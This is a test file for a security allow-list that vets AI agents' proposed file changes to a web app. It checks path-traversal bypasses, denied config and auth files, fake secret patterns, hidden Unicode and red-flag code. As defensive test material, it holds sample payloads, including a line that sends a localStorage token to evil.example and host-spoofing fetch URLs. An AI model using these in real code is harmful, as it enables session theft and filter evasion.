// tests/unit/security/allowlist.test.ts: the agent path allow-list, content scan and red flags
// (docs/security/console-rules.md §3, doc 04 §5.4, doc 05 §1.2, SEC-12, SEC-13). Owner: security-expert; Tess reviews.
// Imports the real module, never a copy. All values below are fake and clearly marked as such.
import { describe, expect, test } from "vitest";
import {
  ALLOW, DENY, LIMITS, checkContent, checkPath, findRedFlags, hasServiceRoleJwt, validateProposalFiles,
} from "../../../netlify/functions/_lib/allowlist.ts";

const jwt = (payload: object, header: object = { alg: "HS256", typ: "JWT" }): string =>
  [Buffer.from(JSON.stringify(header)).toString("base64url"), Buffer.from(JSON.stringify(payload)).toString("base64url"),
    "c2lnbmF0dXJlLW5vdC1yZWFs"].join(".");
const SERVICE_ROLE_JWT = jwt({ iss: "supabase", ref: "exampleref", role: "service_role", iat: 1, exp: 2 });
const ANON_JWT = jwt({ iss: "supabase", ref: "exampleref", role: "anon", iat: 1, exp: 2 });

const one = (path: string, content = "export const x = 1;\n", action: "create" | "update" = "update") =>
  validateProposalFiles([{ path, action, content }]);
const codes = (r: ReturnType<typeof validateProposalFiles>) => r.violations.map(v => v.code);
const kinds = (path: string, content: string, oldContent?: string) => findRedFlags(path, content, oldContent);

describe("paths: bypass attempts are rejected (doc 05 §1.2)", () => {
  test.each([
    ["netlify/functions/x.mts", "path_denied"],
    ["netlify/functions/_lib/allowlist.ts", "path_denied"],
    ["../etc/passwd", "path_dot_segment"],
    ["src/../netlify.toml", "path_dot_segment"],
    ["./src/a.ts", "path_dot_segment"],
    ["src/./a.ts", "path_dot_segment"],
    ["src/score/..", "path_dot_segment"],
    ["/etc/passwd", "path_absolute"],
    ["/src/a.ts", "path_absolute"],
    ["C:/x/a.ts", "path_drive_letter"],
    ["c:src/a.ts", "path_drive_letter"],
    ["src\\a.ts", "path_backslash"],
    ["src\\..\\netlify.toml", "path_backslash"],
    ["src/a\u0000.ts", "path_control_char"],
    ["src/a\n.ts", "path_control_char"],
    ["src/%2e%2e/netlify.toml", "path_encoded"],
    ["src%2f..%2fnetlify.toml", "path_encoded"],
    ["%2e%2e/etc/passwd", "path_encoded"],
    ["src/%5cauth/x.ts", "path_encoded"],
    ["src//a.ts", "path_not_normalised"],
    ["src/a/", "path_not_normalised"],
    ["src/ui/a b.ts", "path_bad_chars"],
    ["src/ui/caf\u00e9.ts", "path_bad_chars"],
    ["src/\uff41uth/x.ts", "path_bad_chars"],              // fullwidth "a"
    ["src/au\u200bth/x.ts", "path_bad_chars"],             // zero-width space
    ["src/ui/x.ts:stream", "path_bad_chars"],              // NTFS alternate data stream
    ["src/PROGRA~1/x.ts", "path_bad_chars"],               // 8.3 short name
    ["src/auth./x.ts", "path_reserved_name"],              // Windows strips the trailing dot: src/auth/x.ts
    ["src/ui/con.ts", "path_reserved_name"],
    ["src/ui/NUL", "path_reserved_name"],
    ["x".repeat(LIMITS.maxPath + 1), "path_too_long"],
    ["", "path_empty"],
  ])("%j → %s", (path, code) => {
    expect(checkPath(path)).toBe(code);
    expect(codes(one(path))).toEqual([code]);
  });

  test("non-string paths are rejected", () => {
    for (const p of [undefined, null, 1, ["src/a.ts"], { toString: () => "src/a.ts" }]) expect(checkPath(p)).toBe("path_empty");
  });

  test("a path of exactly 200 characters is fine; 201 is not", () => {
    const at = "docs/" + "a".repeat(LIMITS.maxPath - 8) + ".md";
    expect(at.length).toBe(LIMITS.maxPath);
    expect(checkPath(at)).toBeNull();
    expect(checkPath("docs/a" + at.slice(5))).toBe("path_too_long");
  });
});

describe("paths: the deny list (console rules §3), deny wins over allow", () => {
  const denied = [
    // server, build, config
    "netlify.toml", "public/_headers", "public/_redirects", "src/_headers", ".claude/agents/orchestrator.md",
    ".github/workflows/a.yml", "package.json", "src/package.json", "public/package.json", "package-lock.json", "pnpm-lock.yaml",
    "vite.config.ts", "src/vite.config.ts", "vitest.config.ts", "tests/vitest.config.ts", "playwright.config.ts",
    "tsconfig.json", "src/tsconfig.json", "tests/tsconfig.e2e.json", "src/.npmrc", "scripts/scan-dist.mjs",
    // git and editor metadata
    "src/.git/config", "src/.gitattributes", ".gitattributes", "docs/.gitmodules", "src/.vscode/tasks.json",
    // secrets by name
    ".env", "src/.env", "src/.env.local", "public/.env.production", "public/cert.pem", "docs/server.key", "tests/id_rsa",
    // install and update
    "public/sw.js", "src/pwa/register.ts", "public/manifest.webmanifest",
    // public/** shadowing the console, auth pages and /api/, or claiming the domain for an app
    "public/console/index.html", "public/console.html", "public/auth/callback/index.html", "public/auth.html",
    "public/api/agents", "public/.well-known/assetlinks.json", "public/.well-known/apple-app-site-association",
    // the console, sign-in, migrations, contracts
    "console/index.html", "console/app.js", "src/console/approve.ts", "src/auth/client.ts", "src/auth/config.ts", "src/ui/auth/landing.ts", "src/ui/auth/view.ts", "src/ui/auth/parts.ts", "src/ui/auth/account-sheet.ts",
    // the rest of the auth/console page graph (F-01): JS/TS modules and image assets
    "src/ui/appearance.ts", "src/ui/copy-pending.ts", "src/ui/copy.ts", "src/ui/dom.ts", "src/ui/links.ts", "src/ui/sheet.ts",
    "src/ui/shell.ts", "src/ui/assets/icons.svg", "src/ui/assets/google-g.svg", "src/ui/Shell.ts",
    // console and sign-in style and copy (F-10): they decide how flags, diffs and the Approve wording look
    "src/ui/tokens.css", "src/copy/console.en.json", "src/copy/auth.en.json", "src/UI/Tokens.css", "src/copy/Console.en.json",
    "auth/index.html", "auth/confirm/index.html", "supabase/migrations/0001_profiles.sql", "src/types/auth.ts",
    "src/types/console.ts",
    // the rules and their tests
    "docs/decisions.md", "docs/security/console-rules.md", "docs/security/reviews/x.md", "tests/security/a.test.ts",
    "tests/unit/security/allowlist.test.ts", "tests/auth/api-matrix.test.ts",
  ];
  test.each(denied)("%s is denied", path => expect(checkPath(path)).toBe("path_denied"));

  test.each([
    "Src/Auth/client.ts", "SRC/auth/client.ts", "src/AUTH/x.ts", "Netlify.toml", "PUBLIC/SW.JS", "public/Sw.js",
    "src/Console/x.ts", "Docs/Security/x.md", "src/.GIT/config", "src/.Git/hooks/pre-commit", "src/types/Auth.ts",
    "public/_Headers", "Package.json", "src/PWA/x.ts",
  ])("case variant %s is still denied", path => expect(checkPath(path)).toBe("path_denied"));

  test("every DENY entry under an ALLOW root is reachable and wins", () => {
    // Build one concrete path per DENY glob that would otherwise be allowed, and check it is denied.
    let checked = 0;
    for (const glob of DENY) {
      const concrete = glob.replace(/^\*\*\//, "src/").replace(/\/\*\*$/, "/x.ts").replace(/\*/g, "x");
      const allowedRoot = ALLOW.some(a => concrete === a || (a.endsWith("/**") && concrete.startsWith(a.slice(0, -2))));
      if (allowedRoot) { checked++; expect(checkPath(concrete), `${glob} → ${concrete}`).toBe("path_denied"); }
    }
    expect(checked).toBeGreaterThan(30);
  });
});

describe("paths: what agents may change", () => {
  test.each([
    "src/score/score.ts", "src/ui/a/b/c.ts", "src/ui/authority.ts", "src/types/forecast.ts", "src/api/open-meteo.ts",
    "public/data/beaches.json", "public/icons/icon.svg", "public/offline.html", "tests/e2e/a.spec.ts",
    "tests/unit/score/score.test.ts", "docs/x.md", "docs/design/ux/auth-flows.md", "docs/plan/build-plan.md", "index.html",
    "README.md", "src/ui/.eslintrc.json", "src/ui/a.b.c.ts", "src/ui/_partial.ts", "src/ui/-x.ts",
  ])("%s is allowed", path => expect(checkPath(path)).toBeNull());

  test("other JSON copy and CSS stay agent-editable; the console and auth decks and tokens.css do not (F-01, F-10)", () => {
    for (const p of ["src/copy/en.json", "src/copy/pages.en.json", "src/ui/auth.css", "src/ui/forecast/forecast.css", "src/ui/forecast/view.ts", "src/ui/assets/sun.svg"])
      expect(checkPath(p), p).toBeNull();
    for (const p of ["src/ui/tokens.css", "src/copy/console.en.json", "src/copy/auth.en.json"]) expect(checkPath(p), p).toBe("path_denied");
    expect(checkPath("src/ui/auth/auth.css")).toBe("path_denied");   // inside the denied sign-in folder
  });

  test.each([
    "knowledge/security-expert/docs/x.md", "how-it-works/index.html", "console.html", "main.ts", "LICENSE", "readme.md",
    "Index.html", "srcx/a.ts",
  ])("%s is not on the allow-list", path => expect(checkPath(path)).toBe("path_not_allowed"));
});

describe("paths: folders that hold denied paths are denied (Juno, wave 3)", () => {
  // A tree entry for a folder path (delete, or a create that replaces the folder with a file) would remove everything
  // under it, so the folder of every deny glob, and every folder above a denied file, is denied.
  const folders = [
    "src/auth", "src/ui/auth", "src/console", "src/pwa", "public/auth", "public/api", "public/console", "public/.well-known",
    "docs/security", "docs/security/reviews", "tests/security", "tests/unit/security", "tests/auth", "supabase",
    "supabase/migrations", "netlify", "netlify/functions", "netlify/functions/_lib", "console", "auth", ".claude", ".github",
    "scripts", "src/types", "src/ui", "tests/unit", "src", "docs", "public", "tests", "src/ui/.git", "src/.vscode", "Src/Auth",
  ];
  test.each(folders)("%s is denied", path => {
    expect(checkPath(path)).toBe("path_denied");
    for (const action of ["delete", "create", "update"] as const) {
      const f = action === "delete" ? { path, action } : { path, action, content: "x" };
      expect(codes(validateProposalFiles([f])), `${action} ${path}`).toEqual(["path_denied"]);
    }
  });
  test.each(["src/auth/", "docs/security/", "src/types/"])("%s with a trailing slash is refused", path =>
    expect(checkPath(path)).toBe("path_not_normalised"));
  test("folders that hold no denied path stay allowed", () => {
    for (const p of ["src/ui/forecast", "src/score", "src/api", "public/data", "public/icons", "tests/e2e", "tests/unit/score", "docs/design", "docs/plan"])
      expect(checkPath(p), p).toBeNull();
    expect(checkPath("src/copy"), "src/copy now holds the F-10 decks").toBe("path_denied");
  });
  test("every DENY folder glob also denies the folder itself", () => {
    let n = 0;
    for (const g of DENY) {
      if (!g.endsWith("/**") || g.startsWith("**/")) continue;
      n++;
      expect(checkPath(g.slice(0, -3)), g).toBe("path_denied");
    }
    expect(n).toBeGreaterThan(15);
  });
});

describe("shape and limits", () => {
  test("not a list, empty list, 11 files", () => {
    expect(codes(validateProposalFiles(null))).toEqual(["not_a_list"]);
    expect(codes(validateProposalFiles({ path: "src/a.ts", action: "create", content: "" }))).toEqual(["not_a_list"]);
    expect(codes(validateProposalFiles([]))).toEqual(["too_few_files"]);
    const eleven = Array.from({ length: LIMITS.maxFiles + 1 }, (_, i) => ({ path: `docs/${i}.md`, action: "create", content: "" }));
    expect(validateProposalFiles(eleven)).toEqual({ ok: false, violations: [{ path: "", code: "too_many_files" }], redFlags: [] });
    expect(validateProposalFiles(eleven.slice(0, LIMITS.maxFiles)).ok).toBe(true);
  });

  test("actions, missing content, content on delete, unknown keys, non-objects", () => {
    expect(codes(validateProposalFiles([{ path: "docs/old.md", action: "delete" }]))).toEqual([]);
    expect(codes(validateProposalFiles([{ path: "docs/old.md", action: "delete", oldContent: "was" }]))).toEqual([]);
    expect(codes(validateProposalFiles([{ path: "docs/old.md", action: "chmod" }]))).toEqual(["bad_action"]);
    expect(codes(validateProposalFiles([{ path: "docs/old.md", action: "DELETE" }]))).toEqual(["bad_action"]);
    expect(codes(validateProposalFiles([{ path: "docs/a.md", action: "create" }]))).toEqual(["content_missing"]);
    expect(codes(validateProposalFiles([{ path: "docs/a.md", action: "update", content: 42 }]))).toEqual(["content_missing"]);
    expect(codes(validateProposalFiles([{ path: "docs/a.md", action: "delete", content: "x" }]))).toEqual(["content_on_delete"]);
    expect(codes(validateProposalFiles([{ path: "docs/a.md", action: "update", content: "", mode: "120000" }]))).toEqual(["bad_file"]);
    expect(codes(validateProposalFiles([{ path: "docs/a.md", action: "update", content: "", sha: null }]))).toEqual(["bad_file"]);
    expect(codes(validateProposalFiles([{ path: "docs/a.md", action: "update", content: "", oldContent: 1 }]))).toEqual(["bad_file"]);
    expect(codes(validateProposalFiles(["docs/a.md", null, [1]]))).toEqual(["bad_file", "bad_file", "bad_file"]);
    expect(codes(validateProposalFiles([Object.assign(Object.create({ path: "x" }), { action: "delete" })]))).toEqual(["bad_file"]);
  });

  test("a denied delete is still denied (deny applies to every action)", () => {
    expect(codes(validateProposalFiles([{ path: "docs/security/console-rules.md", action: "delete" }]))).toEqual(["path_denied"]);
    expect(codes(validateProposalFiles([{ path: "public/sw.js", action: "delete" }]))).toEqual(["path_denied"]);
  });

  test("duplicates (also by case) and file/directory conflicts", () => {
    const f = (path: string) => ({ path, action: "create", content: "" });
    expect(codes(validateProposalFiles([f("docs/a.md"), f("docs/a.md")]))).toEqual(["path_duplicate"]);
    expect(codes(validateProposalFiles([f("docs/a.md"), f("docs/A.md")]))).toEqual(["path_duplicate"]);
    expect(validateProposalFiles([f("docs/a"), f("docs/a/b.md")]).violations).toEqual([{ path: "docs/a", code: "path_conflict" }]);
  });

  test("size: 200 KB passes, one byte more fails, multi-byte characters count as bytes", () => {
    expect(codes(one("docs/a.md", "x".repeat(LIMITS.maxBytes)))).toEqual([]);
    expect(codes(one("docs/a.md", "x".repeat(LIMITS.maxBytes + 1)))).toEqual(["too_large"]);
    expect(codes(one("docs/a.md", "é".repeat(LIMITS.maxBytes / 2 + 1)))).toEqual(["too_large"]); // 2 bytes each
    expect(codes(one("docs/a.md", "x".repeat(201 * 1024)))).toEqual(["too_large"]);
  });

  test("violation paths are safe to log", () => {
    const r = validateProposalFiles([{ path: "src/\u001b[31mred\n" + "y".repeat(500), action: "create", content: "" }]);
    expect(r.violations).toHaveLength(1);
    expect(r.violations[0]!.path).toMatch(/^[\x20-\x7e]{1,200}$/);
  });
});

describe("content: secrets and forbidden text are rejected (doc 05 §1.2, SEC-12)", () => {
  test.each([
    ["src/a.ts", "const k = 'sk-ant-api03-FAKEfakeFAKEfake';", "secret_anthropic_key"],
    ["docs/a.md", "key: sk-ant-admin01-FAKEfakeFAKEfake", "secret_anthropic_key"],
    ["tests/a.test.ts", "const t = 'github_pat_11FAKEFAKEFAKEFAKEFAKE_xx';", "secret_github_token"],
    ["src/a.ts", "const t = 'ghp_FAKEfakeFAKEfakeFAKEfakeFAKEfake1234';", "secret_github_token"],
    ["src/a.ts", "const t = 'gho_FAKEfakeFAKEfakeFAKEfakeFAKEfake1234';", "secret_github_token"],
    ["src/a.ts", "const t = 'ghu_FAKEfakeFAKEfakeFAKEfakeFAKEfake1234';", "secret_github_token"],
    ["src/a.ts", "const t = 'ghs_FAKEfakeFAKEfakeFAKEfakeFAKEfake1234';", "secret_github_token"],
    ["src/a.ts", "const t = 'ghr_FAKEfakeFAKEfakeFAKEfakeFAKEfake1234';", "secret_github_token"],
    ["docs/k.md", "-----BEGIN PRIVATE KEY-----\nFAKE\n-----END PRIVATE KEY-----", "secret_private_key"],
    ["docs/k.md", "-----BEGIN RSA PRIVATE KEY-----", "secret_private_key"],
    ["docs/k.md", "-----BEGIN OPENSSH PRIVATE KEY-----", "secret_private_key"],
    ["docs/k.md", "-----BEGIN EC PRIVATE KEY-----", "secret_private_key"],
    ["docs/k.md", "-----BEGIN ENCRYPTED PRIVATE KEY-----", "secret_private_key"],
    ["docs/k.md", "-----BEGIN PGP PRIVATE KEY BLOCK-----", "secret_private_key"],
    ["src/a.ts", "const k = 'sb_secret_FAKEnotreal1234';", "secret_supabase_secret_key"],
    ["docs/a.md", `"sb_secret_FAKEnotreal1234"`, "secret_supabase_secret_key"],
    ["docs/a.md", `key: ${SERVICE_ROLE_JWT}`, "secret_service_role_jwt"],
    ["public/data/x.json", `{"k":"Bearer ${SERVICE_ROLE_JWT}"}`, "secret_service_role_jwt"],
    ["src/a.ts", "fetch(process.env.X)", "env_in_browser_code"],
    ["src/a.ts", "const e = process['env'];", "env_in_browser_code"],
    ["src/a.ts", "const e = process . env;", "env_in_browser_code"],
    ["public/x.js", "console.log(process.env)", "env_in_browser_code"],
    ["index.html", "<p>process.env.SECRET</p>", "env_in_browser_code"],
    ["src/a.ts", "Netlify.env.get('GITHUB_TOKEN')", "env_in_browser_code"],
    ["src/ui/x.ts", "localStorage.getItem('sb-exampleref-auth-token')", "session_storage_key"],
    ["src/ui/x.ts", "localStorage.getItem('sb-exampleref-auth-token-code-verifier')", "session_storage_key"],
    ["src/ui/x.ts", "const k = 'sb-' + ref + '-auth-token';", "session_storage_key"],
    ["src/ui/x.ts", "const k = `sb-${ref}-auth-token-code-verifier`;", "session_storage_key"],
    ["tests/e2e/x.spec.ts", "page.evaluate(() => localStorage['sb-abc-auth-token'])", "session_storage_key"],
    ["docs/a.md", "the key is sb-abcdefgh-auth-token", "session_storage_key"],
  ])("%s: %s → %s", (path, content, code) => {
    const r = one(path, content);
    expect(r.ok).toBe(false);
    expect(codes(r)).toContain(code);
  });

  test("Supabase's JWT check handles padding, standard base64 and a spaced payload", () => {
    const spaced = ["eyJhbGciOiJIUzI1NiJ9", Buffer.from('{ "role" : "service_role" }').toString("base64"), "sig"].join(".");
    expect(hasServiceRoleJwt(spaced)).toBe(true);
    expect(hasServiceRoleJwt(ANON_JWT)).toBe(false);
    expect(hasServiceRoleJwt("a.b.c and 1.2.3")).toBe(false);
    expect(hasServiceRoleJwt(`prefix.${SERVICE_ROLE_JWT}`)).toBe(true);        // glued to a dotted word: 4 parts
    expect(hasServiceRoleJwt(`${SERVICE_ROLE_JWT}.suffix`)).toBe(true);
  });

  test("process.env is fine outside browser code (tests), and import.meta.env is fine in src", () => {
    expect(codes(one("tests/unit/x.test.ts", "process.env.TZ = 'UTC';"))).toEqual([]);
    expect(codes(one("src/auth-view.ts", "const u = import.meta.env.VITE_SUPABASE_URL;"))).toEqual([]);
  });

  test("public values and docs that name the rules pass", () => {
    expect(codes(one("docs/setup.md",
      `VITE_SUPABASE_PUBLISHABLE_KEY=sb_publishable_EXAMPLEnotreal1234\nnever set SUPABASE_SECRET_KEY or sb_secret_…\n` +
      `anon: ${ANON_JWT}\nkeys start with sk-ant- or github_pat_ or ghp_; the session lives under sb-<ref>-auth-token.\n` +
      "Never read process.env in src/** (this is prose in docs, not browser code).\n"))).toEqual([]);
  });

  test.each([
    ["binary_content", "PNG\u0000\u0001\u0002"],
    ["binary_content", "ansi \u001b[31m red"],
    ["binary_content", "del \u007f"],
    ["invalid_unicode", "lone \ud800 surrogate"],
    ["invalid_unicode", "lone \udc00 surrogate"],
    ["hidden_text", "if (isAdmin\u202e \u2066// check later\u2069 \u2066) {"],   // Trojan Source
    ["hidden_text", "const a\u200b = 1;"],
    ["hidden_text", "x\u2060y"],
    ["hidden_text", "const \u3164 = 1;"],
    ["hidden_text", "text\ufeffmore"],
  ])("%s: %j", (code, content) => expect(checkContent("src/a.ts", content)).toContain(code));

  test("ordinary text passes: tabs, CRLF, form feed, BOM at the start, emoji with ZWJ, accents", () => {
    expect(checkContent("src/a.ts", "\ufeffa\tb\r\nc\fd 👨‍👩‍👧 café ☀️")).toEqual([]);
  });

  test("every file is checked, not just the first; codes are collected per file", () => {
    const r = validateProposalFiles([
      { path: "docs/ok.md", action: "update", content: "fine" },
      { path: "src/a.ts", action: "update", content: "process.env.X; 'sk-ant-api03-FAKEfakeFAKEfake'" },
      { path: "public/sw.js", action: "update", content: "" },
    ]);
    expect(r.ok).toBe(false);
    expect(r.violations).toEqual([
      { path: "src/a.ts", code: "secret_anthropic_key" },
      { path: "src/a.ts", code: "env_in_browser_code" },
      { path: "public/sw.js", code: "path_denied" },
    ]);
  });

  test("a proposal tampered with in Blobs at approve time is rejected the same way (oldContent is ignored)", () => {
    const stored = [{ path: "src/ui/a.ts", action: "update", content: "x", oldContent: "sk-ant-api03-FAKEfakeFAKEfake" },
      { path: ".github/workflows/x.yml", action: "create", content: "on: push" }];
    expect(validateProposalFiles(stored).violations).toEqual([{ path: ".github/workflows/x.yml", code: "path_denied" }]);
  });
});

describe("red flags: shown, never blocking (RedFlagKind)", () => {
  test("the evil example: storage, navigation and a new host; still ok", () => {
    const r = validateProposalFiles([
      { path: "src/ui/card.ts", action: "update", content: "el.textContent = String(score);" },
      { path: "src/ui/evil.ts", action: "create", content: "const t = localStorage.getItem(k); location.href = 'https://evil.example/?t=' + t;" },
      { path: "src/api/meteo.ts", action: "update", content: "fetch('https://api.open-meteo.com/v1/forecast')" },
    ]);
    expect(r.ok).toBe(true);
    expect(r.violations).toEqual([]);
    expect(r.redFlags).toEqual([
      { path: "src/ui/evil.ts", kind: "storage" },
      { path: "src/ui/evil.ts", kind: "navigation" },
      { path: "src/ui/evil.ts", kind: "external_host" },
    ]);
  });

  test.each([
    ["storage", "sessionStorage.setItem('a', b)"],
    ["storage", "const c = document.cookie;"],
    ["storage", "indexedDB.open('x')"],
    ["storage", "await caches.open('v1')"],
    ["storage", "window['localStorage']"],
    ["supabase", "import { createClient } from '@supabase/supabase-js';"],
    ["supabase", "// talks to Supabase"],
    ["supabase", "const { data } = await client.auth.getSession();"],
    ["supabase", "send(session.refresh_token)"],
    ["supabase", "import { signIn } from '../../auth/client.ts';"],
    ["supabase", "const m = await import('../auth/client.ts');"],
    ["navigation", "window.location = url"],
    ["navigation", "location.assign(u)"],
    ["navigation", "location.replace(u)"],
    ["navigation", "document.location.href = u"],
    ["navigation", "window.open(u)"],
    ["navigation", "navigator.sendBeacon('/x', data)"],
    ["navigation", "opener.postMessage(t, '*')"],
    ["navigation", "<meta http-equiv=\"refresh\" content=\"0;url=x\">"],
    ["navigation", "<form action=\"/x\">"],
    ["dynamic_code", "eval(code)"],
    ["dynamic_code", "new Function('return 1')"],
    ["dynamic_code", "setTimeout('alert(1)', 1)"],
    ["dynamic_code", "import(url)"],
    ["dynamic_code", "el.innerHTML = text"],
    ["dynamic_code", "el.insertAdjacentHTML('beforeend', t)"],
    ["dynamic_code", "document.write(x)"],
    ["dynamic_code", "const s = atob('Zm9v');"],
    ["dynamic_code", "String.fromCharCode(108, 111)"],
    ["dynamic_code", "window['loc' + 'ation']"],
    ["dynamic_code", "<a href=\"javascript:void(0)\">"],
    ["new_script", "<script src=\"/x.js\"></script>"],
    ["new_script", "<iframe src=\"/x\"></iframe>"],
    ["new_script", "new Worker('/w.js')"],
    ["new_script", "navigator.serviceWorker.register('/evil-sw.js')"],
    ["new_script", "document.createElement('script')"],
    ["new_script", "importScripts('/x.js')"],
    ["new_script", "<link rel=\"modulepreload\" href=\"/x.js\">"],
    ["external_host", "fetch('https://evil.example/x')"],
    ["external_host", "fetch('https://api.open-meteo.com@evil.example/x')"],     // userinfo trick
    ["external_host", "fetch('https://evil.example#@api.open-meteo.com')"],
    ["external_host", "fetch('https:\\\\evil.example/x')"],                       // backslashes
    ["external_host", "fetch('https:evil.example')"],                             // no slashes
    ["external_host", "fetch('//evil.example/x')"],                               // protocol-relative
    ["external_host", "new WebSocket('wss://evil.example')"],
    ["external_host", "fetch(`https://${host}/x`)"],                              // computed host
    ["external_host", "fetch('https://api.open-meteo.com.evil.example/')"],
    ["external_host", "fetch('https://evilweather.gov/')"],
    ["external_host", "<img src=\"https://evil.example/p.gif\">"],
    ["external_host", "body { background: url(https://evil.example/x.png) }"],
  ])("%s: %s", (kind, content) => {
    expect(kinds("src/ui/x.ts", content)).toContain(kind);
    expect(one("src/ui/x.ts", content).ok).toBe(true);
  });

  test("the app's own hosts and same-origin code raise no flag", () => {
    const clean = [
      "fetch(`https://api.open-meteo.com/v1/forecast?latitude=${lat}`)",
      "fetch('https://marine-api.open-meteo.com/v1/marine')",
      "fetch('https://geocoding-api.open-meteo.com/v1/search')",
      "const forecastPage = 'https://forecast.weather.gov/MapClick.php';",
      "const office = 'https://www.weather.gov/mfl/';",
      "'https://api.open-meteo.com.:443/v1/forecast'",
      "'https://user@api.open-meteo.com/v1/forecast'",                            // userinfo, host is still ours
      "document.createElementNS('http://www.w3.org/2000/svg', 'svg')",
      "el.textContent = `${score} / 100`; // 0-100",
      "import { scoreDay } from './score.ts'; const m = await import('./lazy.ts');",
      "history.replaceState(null, '', '/');",
      "const isWindow = typeof window !== 'undefined';",
    ].join("\n");
    expect(kinds("src/ui/x.ts", clean)).toEqual(["safety_copy"]);   // the weather.gov lines are safety links, nothing else
  });

  test("new_script and external_host count only what is new when oldContent is given", () => {
    const old = "<!doctype html><script type=\"module\" src=\"/src/main.ts\"></script><a href=\"https://github.com/x\">x</a>";
    expect(kinds("index.html", old + "<p>new text</p>", old)).toEqual([]);
    expect(kinds("index.html", old + "<p>new text</p>")).toEqual(["new_script", "external_host"]);  // no oldContent
    expect(kinds("index.html", old.replace("/src/main.ts", "/src/evil.ts"), old)).toEqual(["new_script"]);
    expect(kinds("index.html", old + "<a href=\"https://evil.example\">", old)).toEqual(["external_host"]);
    // Presence-based kinds still count when the old file already had them.
    expect(kinds("src/ui/x.ts", "localStorage.getItem(k)", "localStorage.getItem(k)")).toEqual(["storage"]);
  });

  test("prose (.md, .txt) raises no flags; JSON, HTML, SVG and CSS do", () => {
    expect(kinds("docs/a.md", "localStorage, eval(x), https://evil.example, supabase")).toEqual([]);
    expect(kinds("public/data/beaches.json", '{"nwsSurfZoneUrl":"https://evil.example/rip"}')).toEqual(["safety_copy", "external_host"]);
    expect(kinds("public/icons/x.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>x</script></svg>")).toEqual(["new_script"]);
    expect(kinds("src/ui/x.css", "@import url(https://evil.example/x.css);")).toEqual(["external_host"]);
  });

  test("deletes raise no flags; flags are not computed for invalid files only when the shape is wrong", () => {
    expect(validateProposalFiles([{ path: "src/ui/x.ts", action: "delete" }]).redFlags).toEqual([]);
    const r = validateProposalFiles([{ path: "src/ui/x.ts", action: "update", content: "eval(x); 'sb_secret_FAKEnotreal1234'" }]);
    expect(r.ok).toBe(false);
    expect(r.redFlags).toEqual([{ path: "src/ui/x.ts", kind: "dynamic_code" }]);
  });
});

describe("red flags: safety_copy and runs_locally", () => {
  test("safety_copy: any changed, added or removed line naming D-002 wording or the NWS link", () => {
    const old = '{"lifeguard":"Swim near a lifeguard and obey beach flags","rip":"Official rip current forecast (National Weather Service)"}\n{"title":"Beach Day"}';
    expect(kinds("src/copy/app.en.json", old + "\n{\"x\":1}", old)).toEqual([]);                      // safety lines unchanged
    expect(kinds("src/copy/app.en.json", old.replace("obey beach flags", "have fun"), old)).toEqual(["safety_copy"]);
    expect(kinds("src/copy/app.en.json", '{"title":"Beach Day"}', old)).toEqual(["safety_copy"]);   // removed
    expect(kinds("src/ui/day.ts", "el.textContent = 'Safe to swim today';", "")).toEqual(["safety_copy"]);
    expect(kinds("public/data/beaches.json", '"nwsSurfZoneUrl": "https://forecast.weather.gov/x"', '"nwsSurfZoneUrl": "https://forecast.weather.gov/y"')).toEqual(["safety_copy"]);
    expect(kinds("src/score/caps.ts", "// Lightning risk: leave the beach when you hear thunder")).toEqual(["safety_copy"]);
    expect(kinds("src/ui/x.ts", "el.textContent = score;")).toEqual([]);
  });

  test("safety_copy on a delete, when the stored proposal carries oldContent", () => {
    const del = (oldContent?: string) => validateProposalFiles([{ path: "src/ui/safety.ts", action: "delete", ...(oldContent === undefined ? {} : { oldContent }) }]);
    expect(del("export const LIFEGUARD = 'Swim near a lifeguard and obey beach flags';").redFlags).toEqual([{ path: "src/ui/safety.ts", kind: "safety_copy" }]);
    expect(del("export const x = 1;").redFlags).toEqual([]);
    expect(del().redFlags).toEqual([]);
    expect(del("export const LIFEGUARD = 'lifeguard';").ok).toBe(true);
  });

  test.each([
    ["tests/unit/score/x.test.ts", "expect(1).toBe(1);"],
    ["tests/e2e/a.spec.ts", "test('x', () => {});"],
    ["src/ui/x.ts", "import { execSync } from 'node:child_process';"],
    ["src/ui/x.ts", "const fs = require('fs');"],
    ["src/ui/x.ts", "process.exit(1)"],
    ["src/pwa-ish.ts", "await reg.periodicSync.register('x')"],
    ["src/ui/x.ts", "navigator.registerProtocolHandler('web+beach', '/?u=%s')"],
    ["src/ui/x.ts", "await reg.pushManager.subscribe(opts)"],
  ])("runs_locally: %s %s", (path, content) => {
    expect(kinds(path, content)).toContain("runs_locally");
    expect(one(path, content).ok).toBe(true);
  });

  test("runs_locally is not raised for ordinary browser code or docs", () => {
    expect(kinds("src/ui/x.ts", "import { scoreDay } from '../score/score.ts'; el.textContent = 'x';")).toEqual([]);
    expect(kinds("docs/testing.md", "run node:test and require('x')")).toEqual([]);
  });
});

describe("cost: linear on hostile 200 KB inputs", () => {
  const near = (s: string) => s.repeat(Math.floor((LIMITS.maxBytes - 10) / s.length));
  test.each([
    ["base64 run", near("A")],
    ["dots", near("eyJ.")],
    ["<link", near("<link")],
    ["<script", near("<script ")],
    ["urls", near("https://")],
    ["slashes", near("'//a.")],
    ["imports", near("from '")],
    ["meta", near("<meta ")],
  ])("%s", (_name, content) => {
    const t0 = performance.now();
    validateProposalFiles([{ path: "src/ui/x.ts", action: "update", content, oldContent: content }]);
    expect(performance.now() - t0).toBeLessThan(1500);
  });
});
